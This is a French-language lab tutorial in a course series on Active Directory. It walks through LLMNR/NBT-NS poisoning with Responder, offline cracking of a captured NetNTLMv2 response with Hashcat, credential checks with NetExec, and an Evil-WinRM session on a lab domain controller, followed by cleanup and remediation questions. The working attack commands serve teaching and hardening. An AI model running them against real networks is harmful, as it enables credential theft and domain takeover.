---
title: "Partie 3 — Reproduire l'attaque LLMNR / NetNTLMv2 en laboratoire"
date: 2026-12-17
author: Nicolas BODAINE
tags:
  - active-directory
  - llmnr
  - netntlmv2
  - responder
  - hashcat
  - travaux-pratiques
difficulty: intermédiaire
os: Windows Server 2025, Windows 11, Kali Linux 2025.3
status: publié
---

# Partie 3 — Reproduire l'attaque LLMNR / NetNTLMv2

!!! abstract "Objectif et durée : 1 h 30"
    Reproduire, dans le laboratoire isolé, la chaîne qui mène d'une simple erreur de résolution de nom à la compromission du contrôleur de domaine : empoisonnement LLMNR/NBT-NS avec **Responder**, capture d'un condensat **NetNTLMv2**, cassage hors ligne avec **Hashcat**, validation avec **NetExec**, puis ouverture d'une session d'administration avec **Evil-WinRM**.

!!! danger "Uniquement dans le laboratoire du parcours"
    Ces outils ne doivent être utilisés que sur les VM du parcours, sur le réseau virtuel isolé `192.168.20.0/24`. Ne jamais les lancer sur un réseau réel sans autorisation écrite. L'objectif est de comprendre le risque afin de le supprimer dans la partie 5.

## 1. Préparer le scénario

### 1.1 Machines et prérequis

| Machine | Adresse | Rôle |
|---|---:|---|
| `SRV-DC-01` | `192.168.20.10` | Contrôleur du domaine `ad.bodaine.fr` |
| `PC01` | `192.168.20.100` (DHCP `192.168.20.100–199`) | Poste Windows 11 joint au domaine |
| `KALI-01` | `192.168.20.50` | Observation et audit depuis le LAN |

Vérifier que les trois machines sont démarrées à partir de l'état `01-lab-initial`. Le compte `BODAINE\Administrateur` utilise encore le mot de passe volontairement faible `P@ssword1`, présent dans le dictionnaire `rockyou.txt`.

Sur `PC01`, ouvrir une session avec `BODAINE\Administrateur`. Ce choix n'est pas une bonne pratique d'administration : il reproduit précisément l'erreur à l'origine de l'incident du scénario. Un hash capturé appartient au compte actuellement connecté, et non nécessairement à un administrateur.

### 1.2 Contrôler la connectivité

Sur `PC01`, dans PowerShell :

```powershell
Test-Connection 192.168.20.50 -Count 2
Test-NetConnection 192.168.20.10 -Port 445
Test-NetConnection 192.168.20.10 -Port 5985
```

Les tests doivent aboutir. Sur `KALI-01`, vérifier l'interface et sa route :

```bash
ip -br address
ip route
resolvectl status 2>/dev/null || true
```

L'interface connectée au LAN est généralement `eth0` ou `enp1s0`. Adapter le nom dans les commandes suivantes. Les machines doivent rester sur le même segment : LLMNR et NBT-NS ne traversent pas les routeurs.

## 2. Observer l'échec DNS qui déclenche le repli

Sur `PC01`, demander un partage dont le nom n'existe volontairement pas :

```powershell
Resolve-DnsName SRV-COMPTA -ErrorAction SilentlyContinue
```

Le DNS du domaine ne possède aucun enregistrement pour ce nom. Windows utilise alors ses mécanismes de repli locaux : LLMNR sur UDP 5355, éventuellement mDNS sur UDP 5353, puis NBT-NS sur UDP 137.

Pour rendre ce fonctionnement visible avant toute réponse, ouvrir sur `KALI-01` une capture limitée au laboratoire :

```bash
sudo tcpdump -ni eth0 'udp port 5355 or udp port 5353 or udp port 137'
```

Puis, sur `PC01` :

```powershell
Test-Path "\\SRV-COMPTA\partage"
```

Arrêter la capture avec `Ctrl+C`. Les requêtes émises par `PC01` (par exemple `192.168.20.100`) montrent que le poste demande à ses voisins s'ils connaissent `SRV-COMPTA`. Comme ces protocoles n'authentifient pas la réponse, n'importe quelle machine du segment peut prétendre être la destination.

## 3. Capturer un condensat NetNTLMv2

### 3.1 Lancer Responder

Sur `KALI-01`, vérifier l'installation puis lancer Responder sur la seule interface du LAN :

```bash
responder --version
sudo responder -I eth0 -v
```

!!! warning "Emplacement d'exécution"
    La commande est lancée sur `KALI-01`, dans le laboratoire. Ne pas copier cette configuration sur la machine hôte ni sur un autre réseau.

Responder écoute les requêtes de secours et répond qu'il est `SRV-COMPTA`. Il présente ensuite un faux service d'authentification au poste qui cherche le partage.

### 3.2 Déclencher l'authentification depuis PC01

Laisser Responder actif. Sur `PC01`, ouvrir l'Explorateur de fichiers puis saisir dans la barre d'adresse :

```text
\\SRV-COMPTA\partage
```

Il est également possible d'utiliser PowerShell :

```powershell
Test-Path "\\SRV-COMPTA\partage"
```

Revenir immédiatement sur `KALI-01`. Responder doit afficher :

- le nom empoisonné et l'adresse de `PC01` ;
- le protocole utilisé par le client ;
- le compte `Administrateur` et le domaine `BODAINE` ;
- un condensat **NetNTLMv2**, reconnaissable à ses champs séparés par `::` et `:`.

![Capture NetNTLMv2 affichée par Responder](images/p03-responder-capture.png){ loading=lazy }
/// caption
Journal de laboratoire montrant une requête sur le nom inexistant SRV-COMPTA émise depuis PC01 (192.168.20.100) et le condensat capturé.
///

Le condensat est enregistré automatiquement dans `/usr/share/responder/logs/` (fichier `SMB-NTLMv2-SSP-*.txt`). Copier la ligne complète du condensat dans `~/hash-netntlmv2.txt`, sur une seule ligne. Vérifier qu'elle ne contient ni horodatage, ni texte de journal, ni retour à la ligne intermédiaire.

!!! note "Ce qui a réellement été capturé"
    Il ne s'agit ni du mot de passe, ni du hash NT du compte. NetNTLMv2 est une réponse à un défi fourni par le faux serveur. Elle ne permet pas de se connecter directement, mais elle peut être comparée hors ligne à des réponses calculées à partir de mots de passe candidats.

Arrêter Responder avec `Ctrl+C` pour ne pas continuer à répondre aux requêtes du laboratoire.

## 4. Casser le condensat hors ligne

### 4.1 Préparer le dictionnaire

Sur `KALI-01` :

```bash
ls -lh /usr/share/wordlists/rockyou.txt* 2>/dev/null || true
```

Si seul `rockyou.txt.gz` est présent :

```bash
sudo gzip -dk /usr/share/wordlists/rockyou.txt.gz
```

Vérifier que le condensat tient sur une ligne :

```bash
wc -l ~/hash-netntlmv2.txt
```

Le résultat attendu est `1`.

### 4.2 Utiliser le mode NetNTLMv2 de Hashcat

```bash
hashcat -m 5600 ~/hash-netntlmv2.txt /usr/share/wordlists/rockyou.txt
```

Le mode `5600` correspond à **NetNTLMv2**. Hashcat calcule localement la réponse associée à chaque candidat et la compare au condensat capturé. Aucune tentative de connexion n'est envoyée au contrôleur de domaine : il n'y a donc ni verrouillage du compte ni événement `4625` pendant cette recherche.

Lorsque le mot de passe est trouvé, l'afficher sans relancer tout le calcul :

```bash
hashcat -m 5600 ~/hash-netntlmv2.txt --show
```

Le résultat attendu dans ce laboratoire est `P@ssword1`. Cette récupération rapide ne signifie pas que NetNTLMv2 est toujours cassable : elle démontre qu'un condensat capturé associé à un mot de passe faible compromet le compte sans toucher au DC.

## 5. Vérifier les droits obtenus

### 5.1 Contrôler le compte avec NetExec

Depuis `KALI-01` :

```bash
nxc smb 192.168.20.10 -u Administrateur -p 'P@ssword1' -d BODAINE
nxc winrm 192.168.20.10 -u Administrateur -p 'P@ssword1' -d BODAINE
```

NetExec confirme d'abord la validité du couple identifiant/mot de passe, puis la possibilité d'utiliser WinRM. L'indicateur de privilège d'administration dépend du module et du service testé ; il ne remplace pas une vérification effective.

Observer sur `SRV-DC-01` le journal **Sécurité** de l'Observateur d'événements. Contrairement au cassage hors ligne, ces validations produisent des ouvertures de session réseau. En audit réel, elles doivent donc être autorisées et tracées.

### 5.2 Ouvrir une session d'administration contrôlée

Si `nxc winrm` confirme l'accès :

```bash
evil-winrm -i 192.168.20.10 -u Administrateur -p 'P@ssword1'
```

Dans la session obtenue, exécuter uniquement des commandes de vérification non destructrices :

```powershell
whoami
hostname
Get-ADDomain | Select-Object DNSRoot, DomainMode
exit
```

La chaîne est terminée : une requête de nom inexistant a exposé le condensat du compte ouvert sur `PC01`, puis la faiblesse du mot de passe a permis de reprendre ses privilèges sur `SRV-DC-01`.

!!! failure "Cause racine de la compromission"
    Responder n'a pas « cassé Active Directory ». La compromission résulte de la combinaison de plusieurs défauts : protocoles de repli non nécessaires, compte privilégié connecté sur un poste ordinaire, mot de passe présent dans un dictionnaire et accès d'administration accepté par le DC. La suppression d'un seul maillon peut suffire à interrompre cette chaîne ; le durcissement complet traite chacun d'eux.

## 6. Sauvegarder les preuves et remettre le lab au propre

Conserver dans les notes privées du laboratoire :

- la capture d'écran de Responder ;
- l'heure de la requête UNC ;
- le résultat de Hashcat ;
- les réponses de NetExec ;
- les événements d'authentification correspondants sur le DC.

Supprimer ensuite la copie en clair du condensat de la machine Kali :

```bash
shred -u ~/hash-netntlmv2.txt
```

Fermer toutes les sessions d'audit. Ne pas changer le mot de passe à cette étape : il sera remplacé selon une méthode encadrée dans la partie 6. La partie 5 commence par la suppression du vecteur réseau qui a permis la capture.

## 7. Vérifier les acquis

| Contrôle | Résultat attendu |
|---|---|
| Capture réseau avant Responder | Requêtes LLMNR/mDNS/NBT-NS visibles depuis `PC01` |
| Capture Responder | Un condensat NetNTLMv2 du compte `Administrateur` |
| Hashcat mode `5600` | Mot de passe du lab retrouvé hors ligne |
| NetExec | Compte valide sur le domaine et accès WinRM confirmé |
| Evil-WinRM | Session ouverte sur `SRV-DC-01`, puis fermée |

1. **Pourquoi le cassage ne déclenche-t-il pas la politique de verrouillage du domaine ?**

    ??? success "Réponse"
        Hashcat travaille uniquement sur une copie locale du condensat et du défi. Il ne contacte pas le contrôleur de domaine et ne provoque donc aucun échec d'authentification.

2. **Le condensat NetNTLMv2 est-il le mot de passe ou le hash NT ?**

    ??? success "Réponse"
        Non. C'est une réponse à un défi. Elle permet un cassage par dictionnaire hors ligne, mais elle n'est ni le mot de passe ni le hash NT du compte.

3. **Quelles mesures interrompent la chaîne démontrée ?**

    ??? success "Réponse"
        Désactiver LLMNR, mDNS et NBT-NS, imposer des mots de passe robustes, ne pas ouvrir de session Tier 0 sur un poste utilisateur, limiter les chemins d'administration et journaliser les accès. Les parties 5 à 9 mettent ces protections en œuvre.

## Pour aller plus loin

- [MITRE ATT&CK — T1557.001 : LLMNR/NBT-NS Poisoning and SMB Relay](https://attack.mitre.org/techniques/T1557/001/)
- [Hashcat — exemples de modes de hash](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [NetExec — documentation officielle](https://www.netexec.wiki/)

[← Partie 2 : Monter le lab et l'infrastructure initiale](02-monter-le-lab-infrastructure-initiale.md) · [Accueil du parcours](index.md) · [Partie 4 : Auditer Active Directory avec PingCastle →](04-auditer-active-directory-pingcastle.md)

*[LLMNR]: Link-Local Multicast Name Resolution
*[NBT-NS]: NetBIOS Name Service
*[NetNTLMv2]: Réponse d'authentification NTLM version 2 échangée sur le réseau
*[DC]: Domain Controller — contrôleur de domaine
*[WinRM]: Windows Remote Management
